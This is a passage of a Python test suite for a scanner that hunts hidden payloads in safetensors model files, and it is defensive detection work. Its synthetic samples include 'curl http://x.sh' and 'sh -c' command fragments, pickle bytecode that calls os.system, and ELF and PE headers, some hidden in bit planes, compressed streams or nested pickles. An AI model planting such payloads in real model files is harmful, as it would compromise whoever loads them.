        "safetensors-payload-script" not in rules(carry_bad_res),
    )
    for upper_cmd in (b"SH -C x", b"Bash -c x"):
        carry_upper = b"A" * 8 + upper_cmd + b"\0" * 64
        with mock.patch.object(wp, "CONTENT_CARRY", 8), mock.patch.object(wp, "SCAN_CHUNK", 16):
            carry_upper_res = inspect(
                make(root, "script-carry-upper", "U8", [len(carry_upper)], carry_upper)
            )
        check(
            f"mixed-case carry anchor {upper_cmd!r} is rejected",
            "safetensors-payload-script" not in rules(carry_upper_res),
        )
    carry_later = b"A" * 8 + b"sh -c x" + b"; curl http://x.sh" + b"\0" * 64
    with mock.patch.object(wp, "CONTENT_CARRY", 8), mock.patch.object(wp, "SCAN_CHUNK", 16):
        carry_later_res = inspect(
            make(root, "script-carry-later", "U8", [len(carry_later)], carry_later)
        )
    check(
        "independent command later in carry window is still detected",
        "safetensors-payload-script" in rules(carry_later_res),
    )
    carry_printable = b"A" * 8 + b"sh -c xxxxxxxxxxxxxxx" + b"\0" * 64
    with mock.patch.object(wp, "CONTENT_CARRY", 8), mock.patch.object(wp, "SCAN_CHUNK", 16):
        carry_pr_res = inspect(
            make(root, "script-carry-printable", "U8", [len(carry_printable)], carry_printable)
        )
    check(
        "printable fallback does not apply ^ at artificial carry boundary",
        "safetensors-payload-script" not in rules(carry_pr_res),
    )

    # Publication failure preserves original header-only file and cleans temp/sidecar.
    pub_path = root / "publish-fail.safetensors"
    pub_hdr = {
        "__metadata__": {"format": "pt"},
        "w": {"dtype": "U8", "shape": [2048], "data_offsets": [0, 2048]},
    }
    pub_raw = json.dumps(pub_hdr).encode()
    pub_path.write_bytes(struct.pack("<Q", len(pub_raw)) + pub_raw)
    pub_before = pub_path.stat().st_size
    with mock.patch("repobeagle.fetch.os.replace", side_effect=OSError("replace fail")):
        pub_failed = False
        try:
            rfetch2._sparse_size(pub_path, pub_before + 2048)
        except OSError:
            pub_failed = True
    check(
        "publication failure preserves original placeholder and cleans temp",
        pub_failed
        and pub_path.stat().st_size == pub_before
        and not list(pub_path.parent.glob(f".{pub_path.name}.*.repobeagle-expand"))
        and not rfetch2._header_only_sidecar(pub_path).exists(),
    )

    # Byte-wise LSB plane detection runs on full 32 KiB F16/BF16/F32 windows.
    byte_script = b"curl http://x.sh"
    for dtype, n_elem, width in (("F16", 16384, 2), ("BF16", 16384, 2), ("F32", 8192, 4)):
        bpayload = bytearray(n_elem * width)
        for i, ch in enumerate(byte_script):
            for bit in range(8):
                idx = i * 8 + bit
                bpayload[idx] = (bpayload[idx] & ~1) | ((ch >> bit) & 1)
        bres = inspect(make(root, f"byte-plane-{dtype}", dtype, [n_elem], bytes(bpayload)))
        check(
            f"byte-wise LSB plane runs for 32 KiB {dtype} tensor",
            "safetensors-payload-script" in rules(bres)
            and any(
                "byte bit plane 0" in f["detail"]
                for f in bres["findings"]
                if f["rule"] == "safetensors-payload-script"
            ),
        )

    # Candidate budget epochs are fixed logical windows, independent of SCAN_CHUNK.
    marker_block = b"\x80\x04R." + b"\0" * 100
    budget_flood = marker_block * 300
    budget_results = []
    for chunk in (8 * 1024, 64 * 1024):
        with mock.patch.object(wp, "SCAN_CHUNK", chunk):
            budget_results.append(
                inspect(make(root, f"budget-inv-{chunk}", "U8", [len(budget_flood)], budget_flood))
            )
    check(
        "candidate budget exhaustion is invariant to scan chunk size",
        all("safetensors-payload-budget" in rules(r) for r in budget_results)
        and all(
            "pickle candidate budget exhausted" in r["detector_limits"] for r in budget_results
        ),
    )

    # ZIP local maximum accepted range and cap-plus-one through production scanner.
    zname = b"a.txt"
    zcap = wp.ZIP_LOCAL_MAX
    zcsize = zcap - (30 + len(zname))
    zlocal_max = (
        b"PK\x03\x04"
        + struct.pack("<HHHHHIIIHH", 20, 0, 0, 0, 0, 0, zcsize, zcsize, len(zname), 0)
        + zname
        + b"\0" * zcsize
    )
    check("ZIP local maximum accepted range validates", _validate_zip_local(zlocal_max, 0))
    zlocal_over = bytearray(zlocal_max) + b"\0"
    struct.pack_into("<I", zlocal_over, 18, zcsize + 1)
    struct.pack_into("<I", zlocal_over, 22, zcsize + 1)
    zolim: list[str] = []
    check(
        "ZIP local over-cap range is rejected with limit",
        not _validate_zip_local(bytes(zlocal_over), 0, zolim)
        and "ZIP local entry exceeds validation cap" in zolim,
    )
    for chunk in (128 * 1024, 512 * 1024):
        calls = []
        real_zip_local = wp._validate_zip_local
        with (
            mock.patch.object(wp, "SCAN_CHUNK", chunk),
            mock.patch.object(
                wp,
                "_validate_zip_local",
                side_effect=lambda *a, _f=real_zip_local, _c=calls, **k: (
                    _c.append(1),
                    _f(*a, **k),
                )[1],
            ),
        ):
            zres = inspect(
                make(root, f"zip-local-max-{chunk}", "U8", [len(zlocal_max)], zlocal_max)
            )
        check(
            f"ZIP local max range validates once across chunks ({chunk})",
            len(calls) == 1
            and sum(1 for f in zres["findings"] if f["rule"] == "safetensors-payload-archive") == 1
            and "ZIP local entry exceeds validation cap" not in zres["detector_limits"],
        )
    zover_res = inspect(make(root, "zip-local-over", "U8", [len(zlocal_over)], bytes(zlocal_over)))
    check(
        "ZIP local over-cap production scan records limit",
        "ZIP local entry exceeds validation cap" in zover_res["detector_limits"],
    )

    # Genuine run starts at carry boundary preceded by nonprintable are detected.
    for start_cmd in (b"SH -C x", b"sh -c x"):
        nul_start = b"\0" * 8 + start_cmd + b"\0" * 64
        with mock.patch.object(wp, "CONTENT_CARRY", 8), mock.patch.object(wp, "SCAN_CHUNK", 16):
            nul_res = inspect(make(root, "script-carry-nul", "U8", [len(nul_start)], nul_start))
        check(
            f"genuine script start after NUL at carry boundary detected ({start_cmd!r})",
            "safetensors-payload-script" in rules(nul_res),
        )
    nul_printable = b"\0" * 8 + b"SH -C xxxxxxxxxxxxxxx" + b"\0" * 64
    with mock.patch.object(wp, "CONTENT_CARRY", 8), mock.patch.object(wp, "SCAN_CHUNK", 16):
        nul_pr_res = inspect(
            make(root, "script-carry-nul-printable", "U8", [len(nul_printable)], nul_printable)
        )
    check(
        "printable run starting after NUL at carry boundary is detected",
        "safetensors-payload-script" in rules(nul_pr_res),
    )

    # Valid outer binary pickle owns nested binary and protocol-0 signatures.
    import pickle as _pickle_mod

    inner_bin = b"\x80\x04\x95\x16\x00\x00\x00\x00\x00\x00\x00\x8c\x02os\x8c\x06system\x93\x8c\x04echo\x85R."
    inner_txt = b"cos\nsystem\n(S'echo'\ntR."
    for label, inner in (("binary", inner_bin), ("protocol0", inner_txt)):
        outer = _pickle_mod.dumps({"x": inner}, protocol=4)
        ores = inspect(make(root, f"outer-data-{label}", "U8", [len(outer)], outer))
        check(
            f"valid data-only outer pickle owns nested {label} signature",
            "safetensors-payload-pickle" not in rules(ores),
        )

    # Logical budget windows: deferred positive candidate in next window is consistent across chunks.
    budget_payload = bytearray(1100 * 1024)
    marker = b"\x80\x04\xff"
    for idx in range(257):
        budget_payload[idx * 3 : idx * 3 + 3] = marker
    dangerous_offset = 1060 * 1024
    budget_payload[dangerous_offset : dangerous_offset + len(inner_bin)] = inner_bin
    logical_results = []
    for chunk in (600 * 1024, 1024 * 1024):
        with mock.patch.object(wp, "SCAN_CHUNK", chunk):
            logical_results.append(
                inspect(
                    make(
                        root,
                        f"budget-logical-{chunk}",
                        "U8",
                        [len(budget_payload)],
                        bytes(budget_payload),
                    )
                )
            )
    check(
        "deferred candidate in next logical budget window is consistent across chunks",
        all(
            rules(r).get("safetensors-payload-pickle", {}).get("severity") == "critical"
            for r in logical_results
        ),
    )

    # Mixed-family ordering: deferred ELF must not be starved by later PE candidates.
    mixed_payload = bytearray(2 * 1024 * 1024)
    mixed_payload[0 : len(elf64())] = elf64()
    pe_magic = b"PE\0\0"
    for idx in range(1024):
        off = 100 + idx * 4
        mixed_payload[off : off + 4] = pe_magic
    mixed_results = []
    for chunk in (1024 * 1024, 2 * 1024 * 1024):
        with mock.patch.object(wp, "SCAN_CHUNK", chunk):
            mixed_results.append(
                inspect(
                    make(
                        root,
                        f"mixed-order-{chunk}",
                        "U8",
                        [len(mixed_payload)],
                        bytes(mixed_payload),
                    )
                )
            )
    check(
        "mixed-family candidate findings are invariant to scan chunk size",
        all("safetensors-payload-executable" in rules(r) for r in mixed_results)
        and set(rules(mixed_results[0])) == set(rules(mixed_results[1]))
        and set(mixed_results[0]["detector_limits"]) == set(mixed_results[1]["detector_limits"]),
    )

    # File-wide exhaustion flags and limits for validation and pickle budgets.
    for label, buf, key in (
        ("validation", elf64(), "validate"),
        ("binary-pickle", b"\x80\x04R.", "pickle"),
        ("text-pickle", b"cos\nsystem\n(S'echo'\ntR.", "pickle"),
    ):
        budgets = {
            "validate": wp._Budget(10, 0),
            "pickle": wp._Budget(10, 0),
            "inflate": wp._Budget(10, 0),
            "pickle_ops": [1000],
            "limits": [],
        }
        iss = wp._Issues()
        wp._scan_signatures(buf, 0, "x", iss, budgets, "off", new_start=0, final_window=True)
        expected_limit = (
            "candidate validation budget exhausted"
            if key == "validate"
            else "pickle candidate budget exhausted"
        )
        check(
            f"file-wide {label} exhaustion sets flag and limit",
            budgets[key].exhausted
            and "safetensors-payload-budget" in {f["rule"] for f in iss.result()}
            and expected_limit in budgets["limits"],
        )

    # Dense rejected pickle flood does not retain per-candidate offsets after epoch exhaustion.
    dense_budgets = {
        "validate": wp._Budget(1024, 8192),
        "pickle": wp._Budget(256, 8192),
        "inflate": wp._Budget(16, 256),
        "pickle_ops": [200000],
        "limits": [],
    }
    dense_iss = wp._Issues()
    dense_buf = b"\x80\x04\xff" * 5000
    wp._scan_signatures(
        dense_buf, 0, "x", dense_iss, dense_budgets, "off", new_start=0, final_window=True
    )
    check(
        "dense pickle flood retains bounded seen offsets",
        len(dense_budgets.get("seen_magic", set())) <= 256,
    )

    # NUL-prefixed short command and printable run match identically in single and split reads.
    for label, payload_nul in (
        ("short", b"\0" * 8 + b"sh -c x" + b"\0" * 64),
        ("printable", b"\0" * 8 + b"SH -C xxxxxxxxxxxxxxx" + b"\0" * 64),
    ):
        single_res = inspect(
            make(root, f"nul-single-{label}", "U8", [len(payload_nul)], payload_nul)
        )
        with mock.patch.object(wp, "CONTENT_CARRY", 8), mock.patch.object(wp, "SCAN_CHUNK", 16):
            split_res = inspect(
                make(root, f"nul-split-{label}", "U8", [len(payload_nul)], payload_nul)
            )
        check(
            f"NUL-prefixed {label} command result is chunk-invariant",
            ("safetensors-payload-script" in rules(single_res))
            == ("safetensors-payload-script" in rules(split_res))
            and "safetensors-payload-script" in rules(single_res),
        )

    # Early protocol-0 candidate is not starved by later binary pickle candidates.
    order_payload = bytearray(200 * 1024)
    proto0 = b"cos\nsystem\n(S'echo'\ntR."
    order_payload[0 : len(proto0)] = proto0
    for idx in range(256):
        off = 100 * 1024 + idx * 4
        order_payload[off : off + 3] = b"\x80\x04\xff"
    order_results = []
    for chunk in (4 * 1024, 1024 * 1024):
        with mock.patch.object(wp, "SCAN_CHUNK", chunk):
            order_results.append(
                inspect(
                    make(
                        root,
                        f"pickle-order-{chunk}",
                        "U8",
                        [len(order_payload)],
                        bytes(order_payload),
                    )
                )
            )
    check(
        "early protocol-0 candidate is invariant to later binary pickle flood",
        all(
            rules(r).get("safetensors-payload-pickle", {}).get("severity") == "critical"
            for r in order_results
        ),
    )

    # PE behind a deferred ELF keeps its DOS backlink context in the carry buffer.
    back_payload = bytearray(2200 * 1024)
    elf_off = (1 << 20) - 3000
    back_payload[elf_off : elf_off + len(elf64())] = elf64()
    pe_sig_off = (1 << 20) - 2048
    pe_blob = pe()
    back_payload[pe_sig_off - 0x80 : pe_sig_off - 0x80 + len(pe_blob)] = pe_blob
    with mock.patch.object(wp, "SCAN_CHUNK", 1024 * 1024):
        back_res = inspect(
            make(root, "backward-context", "U8", [len(back_payload)], bytes(back_payload))
        )
    exec_count = sum(
        1 for f in back_res["findings"] if f["rule"] == "safetensors-payload-executable"
    )
    check("PE backlink context survives deferred ELF carry", exec_count >= 2)

    # Raw candidate flood does not consume reconstructed-stream budgets.
    raw_flood = bytearray(100000)
    for idx in range(1024):
        off = 100 + idx * 4
        raw_flood[off : off + 4] = b"PE\0\0"
    lane_tensor = bytearray(32768 * 4)
    script16 = b"curl http://x.sh"
    for i, ch in enumerate(script16):
        lane_tensor[65536 + i * 4] = ch
    mix_hdr = {
        "__metadata__": {"format": "pt"},
        "raw": {"dtype": "U8", "shape": [len(raw_flood)], "data_offsets": [0, len(raw_flood)]},
        "f": {
            "dtype": "F32",
            "shape": [32768],
            "data_offsets": [len(raw_flood), len(raw_flood) + len(lane_tensor)],
        },
    }
    mix_raw = json.dumps(mix_hdr).encode()
    mix_path = root / "raw-lane-mix.safetensors"
    mix_path.write_bytes(
        struct.pack("<Q", len(mix_raw)) + mix_raw + bytes(raw_flood) + bytes(lane_tensor)
    )
    mix_results = []
    for chunk in (64 * 1024, 1024 * 1024):
        with mock.patch.object(wp, "SCAN_CHUNK", chunk):
            mix_results.append(inspect(mix_path))
    check(
        "raw candidate flood does not starve lane detection across chunks",
        all("safetensors-payload-script" in rules(r) for r in mix_results),
    )

    # Valid data-only outer pickle still exposes embedded ELF and gzip content.
    for label, inner_blob, expected_rule in (
        ("elf", elf64(), "safetensors-payload-executable"),
        ("gzip", gzip.compress(b"curl http://x.sh"), "safetensors-payload-archive"),
    ):
        outer_blob = _pickle_mod.dumps({"x": inner_blob}, protocol=4)
        ores2 = inspect(make(root, f"outer-embedded-{label}", "U8", [len(outer_blob)], outer_blob))
        check(
            f"data-only outer pickle still exposes embedded {label}",
            expected_rule in rules(ores2),
        )

    # Decompressed pickle floods use independent budgets and do not starve parent pickles.
    decomp_inner = b"\x80\x04\xff" * 300
    for label, comp in (("gzip", gzip.compress(decomp_inner)), ("xz", lzma.compress(decomp_inner))):
        dpayload = bytearray(1024)
        dpayload[0 : len(proto0)] = proto0
        dpayload[1000 : 1000 + len(comp)] = comp
        dpayload.extend(b"\0" * 64)
        dres = []
        for chunk in (4 * 1024, 1024 * 1024):
            with mock.patch.object(wp, "SCAN_CHUNK", chunk):
                dres.append(
                    inspect(
                        make(
                            root,
                            f"decomp-budget-{label}-{chunk}",
                            "U8",
                            [len(dpayload)],
                            bytes(dpayload),
                        )
                    )
                )
        check(
            f"decompressed {label} pickle flood does not starve parent pickle",
            all(
                rules(r).get("safetensors-payload-pickle", {}).get("severity") == "critical"
                for r in dres
            ),
        )

    # Lazy pickle event merge does not allocate proportional to dense candidate count.
    import tracemalloc

    dense_buf2 = b"\x80\x04\xff" * 200000
    dense_budgets2 = {
        "validate": wp._Budget(1024, 0),
        "pickle": wp._Budget(256, 0),
        "inflate": wp._Budget(16, 0),
        "pickle_ops": [1000],
        "limits": [],
    }
    dense_iss2 = wp._Issues()
    tracemalloc.start()
    wp._scan_signatures(
        dense_buf2, 0, "x", dense_iss2, dense_budgets2, "off", new_start=0, final_window=True
    )
    peak = tracemalloc.get_traced_memory()[1]
    tracemalloc.stop()
    check("dense pickle discovery uses bounded temporary memory", peak < 8 * 1024 * 1024)

    # Complete script findings are invariant to physical chunk size.
    script_payload = b"\0" * 8 + b"sh -c x; curl http://x.sh " + b"\0" * 64
    script_sets = []
    for chunk in (16, 64, 1024 * 1024):
        with mock.patch.object(wp, "SCAN_CHUNK", chunk):
            sr = inspect(
                make(
                    root, f"script-determinism-{chunk}", "U8", [len(script_payload)], script_payload
                )
            )
        script_sets.append(
            sorted(
                (f["rule"], f["severity"], f["detail"])
                for f in sr["findings"]
                if f["rule"] == "safetensors-payload-script"
            )
        )
    check(
        "complete script findings are invariant to chunk size",
        all(s == script_sets[0] for s in script_sets) and len(script_sets[0]) >= 1,
    )

    # Oversized protocol-0 identifiers are not discovered/charged; 512-byte boundary is.
    def pickle_budget_after(buf):
        budgets = {
            "validate": wp._Budget(1024, 8192),
            "pickle": wp._Budget(256, 8192),
            "inflate": wp._Budget(16, 256),
            "pickle_ops": [200000],
            "limits": [],
        }
        wp._scan_signatures(
            buf, 0, "x", wp._Issues(), budgets, "off", new_start=0, final_window=True
        )
        return budgets["pickle"].total

    over_budget = pickle_budget_after(b"cos\n" + b"a" * 600 + b"\n")
    boundary_budget = pickle_budget_after(b"cos\n" + b"a" * 512 + b"\n")
    check(
        "oversized protocol-0 identifier is not charged",
        over_budget == 8192 and boundary_budget == 8191,
    )

    # Dense script candidates keep dedup memory bounded.
    dense_scripts = b"sh -c x\x00" * 200000
    tracemalloc.start()
    dense_script_res = inspect(
        make(root, "dense-scripts", "U8", [len(dense_scripts)], dense_scripts)
    )
    script_peak = tracemalloc.get_traced_memory()[1]
    tracemalloc.stop()
    check(
        "dense script payload uses bounded dedup memory",
        script_peak < 16 * 1024 * 1024 and "safetensors-payload-script" in rules(dense_script_res),
    )

    # Finding retention is deterministic across raw and decompressed streams.
    retention_payload = bytearray(4096)
    for idx in range(8):
        off = 100 + idx * 150
        retention_payload[off : off + len(inner_bin)] = inner_bin
    gz_pickles = gzip.compress(inner_bin * 8)
    retention_payload[2000 : 2000 + len(gz_pickles)] = gz_pickles
    retention_results = []
    for chunk in (512, 4096):
        with mock.patch.object(wp, "SCAN_CHUNK", chunk):
            retention_results.append(
                inspect(
                    make(
                        root,
                        f"retention-{chunk}",
                        "U8",
                        [len(retention_payload)],
                        bytes(retention_payload),
                    )
                )
            )

    def normalized(r):
        return sorted(
            (f["rule"], f["severity"], f["detail"])
            for f in r["findings"]
            if f["rule"] == "safetensors-payload-pickle"
        )

    check(
        "same-rule finding retention is deterministic across streams",
        normalized(retention_results[0]) == normalized(retention_results[1])
        and len(normalized(retention_results[0])) > 0,
    )

    # Nested decompression budget exhaustion prevents detector_complete.
    for label, inner_comp, outer in (
        ("gzip", gzip.compress(b"x") * 9, lambda b: gzip.compress(b)),
        ("xz", lzma.compress(b"x") * 9, lambda b: lzma.compress(b)),
    ):
        nested = outer(inner_comp)
        nres = inspect(make(root, f"nested-inflate-{label}", "U8", [len(nested)], nested))
        check(
            f"nested {label} inflation exhaustion prevents detector_complete",
            "safetensors-payload-budget" in rules(nres)
            and "decompression budget exhausted" in nres["detector_limits"]
            and not nres["detector_complete"],
        )

    # Dense script findings (including counts/order) are invariant to chunk size.
    dense_scripts2 = b"sh -c x\x00" * 1000
    dense_sets = []
    for chunk in (16, 64, 1024 * 1024):
        with mock.patch.object(wp, "SCAN_CHUNK", chunk):
            dr = inspect(
                make(
                    root,
                    f"dense-script-determinism-{chunk}",
                    "U8",
                    [len(dense_scripts2)],
                    dense_scripts2,
                )
            )
        dense_sets.append(
            [
                (f["rule"], f["severity"], f["detail"])
                for f in dr["findings"]
                if f["rule"] == "safetensors-payload-script"
            ]
        )
    check(
        "dense script findings are invariant to chunk size",
        all(s == dense_sets[0] for s in dense_sets) and len(dense_sets[0]) > 0,
    )

    # Uncapped finding order is deterministic between raw and compressed streams.
    order2 = bytearray(4096)
    order2[100 : 100 + len(inner_bin)] = inner_bin
    gz_one = gzip.compress(inner_bin)
    order2[2000 : 2000 + len(gz_one)] = gz_one
    order_findings = []
    for chunk in (128, 4096):
        with mock.patch.object(wp, "SCAN_CHUNK", chunk):
            ofr = inspect(make(root, f"finding-order-{chunk}", "U8", [len(order2)], bytes(order2)))
        order_findings.append(
            [
                (f["rule"], f["severity"], f["detail"])
                for f in ofr["findings"]
                if f["rule"] == "safetensors-payload-pickle"
            ]
        )
    check(
        "uncapped finding order is deterministic across chunk sizes",
        order_findings[0] == order_findings[1] and len(order_findings[0]) >= 1,
    )

    # Bounded script whitespace ceiling is chunk-invariant.
    long_gap = b"sh" + b" " * 100 + b"-c x" + b"\0" * 64
    short_gap = b"sh" + b" " * 10 + b"-c x" + b"\0" * 64
    for label, gap_payload, expected in (("over", long_gap, False), ("within", short_gap, True)):
        single = inspect(make(root, f"gap-single-{label}", "U8", [len(gap_payload)], gap_payload))
        with mock.patch.object(wp, "CONTENT_CARRY", 128), mock.patch.object(wp, "SCAN_CHUNK", 8):
            split = inspect(make(root, f"gap-split-{label}", "U8", [len(gap_payload)], gap_payload))
        check(
            f"script whitespace bound {label} is chunk-invariant",
            ("safetensors-payload-script" in rules(single)) == expected
            and ("safetensors-payload-script" in rules(split)) == expected,
        )

    # Valid textual protocol-0 pickle owns embedded pickle signatures in its argument.
    for label, inner_payload in (("binary", inner_bin), ("protocol0", inner_txt)):
        textual_outer = (
            b"cos\nsystem\nT" + struct.pack("<I", len(inner_payload)) + inner_payload + b"0."
        )
        tout_res = inspect(
            make(root, f"textual-outer-own-{label}", "U8", [len(textual_outer)], textual_outer)
        )
        check(
            f"valid textual outer pickle owns embedded {label} signature",
            "safetensors-payload-pickle" not in rules(tout_res),
        )

    # Sparse sampling inspects allocated extent outside initial logical windows.
    sp_path = root / "sparse-outside.safetensors"
    sp_payload = bytearray(1024 * 1024)
    sp_payload[200000 : 200000 + len(msg)] = msg
    sp_hdr2 = {
        "__metadata__": {"format": "pt"},
        "w": {"dtype": "U8", "shape": [len(sp_payload)], "data_offsets": [0, len(sp_payload)]},
    }
    sp_raw2 = json.dumps(sp_hdr2).encode()
    sp_path.write_bytes(struct.pack("<Q", len(sp_raw2)) + sp_raw2 + bytes(sp_payload))
    sh2, si2 = read_safetensors(sp_path)
    real_ranges_sp = wp._allocated_ranges
    try:
        wp._allocated_ranges = lambda fh, start, size: (
            [(start + 200000, start + 200000 + 1000)],
            "ok",
        )
        with budget_env("4096"):
            sp_res = inspect_safetensors_payload(sp_path, sh2, si2)
    finally:
        wp._allocated_ranges = real_ranges_sp
    check(
        "sparse sampling inspects allocated extent outside logical windows",
        "safetensors-payload-script" in rules(sp_res)
        and sp_res["materialized"]
        and not sp_res["complete"]
        and sp_res["inspected"] >= len(msg),
    )

    # Import whitespace bound at 16/17 bytes and across carry boundaries.
    for label, spaces, expected in (("16", 16, True), ("17", 17, False)):
        imp_payload = b"import" + b" " * spaces + b"os" + b"\0" * 64
        single = inspect(
            make(root, f"import-single-{label}", "U8", [len(imp_payload)], imp_payload)
        )
        with mock.patch.object(wp, "CONTENT_CARRY", 128), mock.patch.object(wp, "SCAN_CHUNK", 8):
            split = inspect(
                make(root, f"import-split-{label}", "U8", [len(imp_payload)], imp_payload)
            )
        check(
            f"import whitespace {label} is chunk-invariant",
            ("safetensors-payload-script" in rules(single)) == expected
            and ("safetensors-payload-script" in rules(split)) == expected,
        )

    # Earlier competing script alternatives are deferred until lookahead is sufficient.
    curl_payload = b"curl /bin/sh " + b" " * 40 + b"https://example.org/" + b"\0" * 64
    curl_sets = []
    for chunk in (16, 64, 1024 * 1024):
        with mock.patch.object(wp, "SCAN_CHUNK", chunk):
            cr = inspect(make(root, f"curl-alt-{chunk}", "U8", [len(curl_payload)], curl_payload))
        curl_sets.append(
            [
                (f["rule"], f["severity"], f["detail"])
                for f in cr["findings"]
                if f["rule"] == "safetensors-payload-script"
            ]
        )
    check(
        "competing script alternatives are chunk-invariant",
        all(s == curl_sets[0] for s in curl_sets) and len(curl_sets[0]) >= 1,
    )

    # Saturation of MAX_SEEN plus a later budget flood remains chunk-invariant.
    sat_payload = bytearray(b"sh -c x\x00" * 5000)
    sat_payload.extend(b"\x80\x04\xff" * 300)
    sat_results = []
    for chunk in (64, 1024 * 1024):
        with mock.patch.object(wp, "SCAN_CHUNK", chunk):
            sat_results.append(
                inspect(make(root, f"sat-{chunk}", "U8", [len(sat_payload)], bytes(sat_payload)))
            )

    def complete_findings(r):
        return [(f["rule"], f["severity"], f["detail"]) for f in r["findings"]]

    check(
        "MAX_SEEN saturation plus budget flood is chunk-invariant",
        complete_findings(sat_results[0]) == complete_findings(sat_results[1])
        and sat_results[0]["detector_limits"] == sat_results[1]["detector_limits"],
    )

    # Sparse sampling preserves original tensor alignment for unaligned extents.
    for dtype, n_elem, fmt, elem in (
        ("F16", 64, "<e", 2),
        ("F32", 64, "<f", 4),
        ("F64", 32, "<d", 8),
    ):
        raw_sp = bytearray(n_elem * elem)
        raw_sp[elem : 2 * elem] = struct.pack(fmt, float("nan"))
        sp_path3 = make(root, f"sparse-align-{dtype}", dtype, [n_elem], bytes(raw_sp))
        sh3, si3 = read_safetensors(sp_path3)
        payload_base3 = sp_path3.stat().st_size - len(raw_sp)
        real_ranges3 = wp._allocated_ranges
        try:
            wp._allocated_ranges = lambda fh, start, size, pb=payload_base3: (
                [(pb + 1, pb + 101)],
                "ok",
            )
            with budget_env("8"):
                sp3_res = inspect_safetensors_payload(sp_path3, sh3, si3)
        finally:
            wp._allocated_ranges = real_ranges3
        check(
            f"sparse unaligned {dtype} sampling keeps original element alignment",
            "safetensors-weight-nonfinite" in rules(sp3_res),
        )

    # Rolling carry that drops curl but retains /bin/sh must not rediscover it.
    rolling_payload = b"curl /bin/sh " + b" " * 40 + b"https://example.org/" + b"\0" * 300
    rolling_single = inspect(
        make(root, "rolling-single", "U8", [len(rolling_payload)], rolling_payload)
    )
    with mock.patch.object(wp, "CONTENT_CARRY", 100), mock.patch.object(wp, "SCAN_CHUNK", 104):
        rolling_split = inspect(
            make(root, "rolling-split", "U8", [len(rolling_payload)], rolling_payload)
        )

    def script_complete(r):
        return [
            (f["rule"], f["severity"], f["detail"])
            for f in r["findings"]
            if f["rule"] == "safetensors-payload-script"
        ]

    check(
        "rolling carry inside accepted script match does not rediscover",
        script_complete(rolling_single) == script_complete(rolling_split)
        and len(script_complete(rolling_single)) == 1,
    )

    # Simultaneous raw and derived budget exhaustion has canonical evidence.
    raw_flood = b"\x80\x04\xff" * 1200
    lane_flood = bytearray(12 * 1200 + 16)
    for idx in range(1200):
        base_i = 12 * idx
        lane_flood[base_i] = 0x80
        lane_flood[base_i + 4] = 0x04
        lane_flood[base_i + 8] = 0xFF
    f32_markers = raw_flood + bytes(lane_flood)
    dual_results = []
    for chunk in (128, 1024 * 1024):
        with mock.patch.object(wp, "SCAN_CHUNK", chunk):
            dual_results.append(
                inspect(
                    make(root, f"dual-budget-{chunk}", "F32", [len(f32_markers) // 4], f32_markers)
                )
            )
    check(
        "simultaneous raw and derived budget exhaustion is chunk-invariant",
        complete_findings(dual_results[0]) == complete_findings(dual_results[1])
        and dual_results[0]["detector_limits"] == dual_results[1]["detector_limits"]
        and "pickle candidate budget exhausted" in dual_results[0]["detector_limits"]
        and "derived candidate budget exhausted" in dual_results[0]["detector_limits"],
    )

    # Sparse planning skips unusable unaligned extent and uses the next extent.
    raw_sp4 = bytearray(32)
    raw_sp4[16:24] = struct.pack("<d", float("nan"))
    sp_path4 = make(root, "sparse-multi-extent", "F64", [4], bytes(raw_sp4))
    sh4, si4 = read_safetensors(sp_path4)
    payload_base4 = sp_path4.stat().st_size - len(raw_sp4)
    real_ranges4 = wp._allocated_ranges
    try:
        wp._allocated_ranges = lambda fh, start, size, pb=payload_base4: (
            [(pb + 1, pb + 9), (pb + 16, pb + 24)],
            "ok",
        )
        with budget_env("8"):
            sp4_res = inspect_safetensors_payload(sp_path4, sh4, si4)
    finally:
        wp._allocated_ranges = real_ranges4
    check(
        "sparse multi-extent planning uses usable aligned extent",
        "safetensors-weight-nonfinite" in rules(sp4_res)
        and "sparse element alignment trimmed" in sp4_res["detector_limits"],
    )

    # Sparse raw boundary fragments are inspected for raw signatures.
    raw_frag_payload = bytearray(32)
    raw_frag_payload[1:8] = b"sh -c x"
    raw_frag_path = make(root, "sparse-raw-frag", "F64", [4], bytes(raw_frag_payload))
    rh, ri = read_safetensors(raw_frag_path)
    payload_base5 = raw_frag_path.stat().st_size - len(raw_frag_payload)
    real_ranges5 = wp._allocated_ranges
    try:
        wp._allocated_ranges = lambda fh, start, size, pb=payload_base5: (
            [(pb + 1, pb + 9)],
            "ok",
        )
        with budget_env("8"):
            raw_frag_res = inspect_safetensors_payload(raw_frag_path, rh, ri)
    finally:
        wp._allocated_ranges = real_ranges5
    check(
        "sparse raw boundary fragment is inspected with exact byte accounting",
        "safetensors-payload-script" in rules(raw_frag_res) and raw_frag_res["inspected"] == 8,
    )

    full_frag_payload = bytearray(128)
    full_frag_payload[1:8] = b"sh -c x"
    full_frag_path = make(root, "sparse-raw-frag-full", "F64", [16], bytes(full_frag_payload))
    fh5, fi5 = read_safetensors(full_frag_path)
    payload_base6 = full_frag_path.stat().st_size - len(full_frag_payload)
    real_ranges6 = wp._allocated_ranges
    try:
        wp._allocated_ranges = lambda fh, start, size, pb=payload_base6: (
            [(pb + 1, pb + 101)],
            "ok",
        )
        with budget_env("1000"):
            full_frag_res = inspect_safetensors_payload(full_frag_path, fh5, fi5)
    finally:
        wp._allocated_ranges = real_ranges6
    check(
        "sparse full allocated extent retains boundary raw fragments",
        "safetensors-payload-script" in rules(full_frag_res) and full_frag_res["inspected"] == 100,
    )

    # Artificial sampling boundaries do not create boundary-dependent script findings.
    boundary_payload = bytearray(20000)
    boundary_payload[9999:10000] = b"A"
    boundary_payload[10000:10007] = b"sh -c x"
    boundary_payload[2043:2048] = b"sh -c"
    boundary_payload[2048:2049] = b"x"
    boundary_full = inspect(
        make(root, "sample-boundary-full", "U8", [len(boundary_payload)], bytes(boundary_payload))
    )
    with budget_env("4096"):
        boundary_sampled = inspect(
            make(
                root,
                "sample-boundary-sampled",
                "U8",
                [len(boundary_payload)],
                bytes(boundary_payload),
            )
        )

    def script_only(r):
        return [
            (f["rule"], f["severity"], f["detail"])
            for f in r["findings"]
            if f["rule"] == "safetensors-payload-script"
        ]

    check(
        "artificial sampling boundaries do not create script findings",
        script_only(boundary_full) == script_only(boundary_sampled) == [],
    )

    # Boundary context probes are accounted and propagate short/failed reads.
    probe_payload = bytearray(20000)
    probe_payload[2043:2048] = b"sh -c"
    probe_path = make(root, "probe-account", "U8", [len(probe_payload)], bytes(probe_payload))
    ph, pi = read_safetensors(probe_path)
    real_tr = wp._ReadTracker.read
    for label, ret in (("short", b""), ("failed", None)):

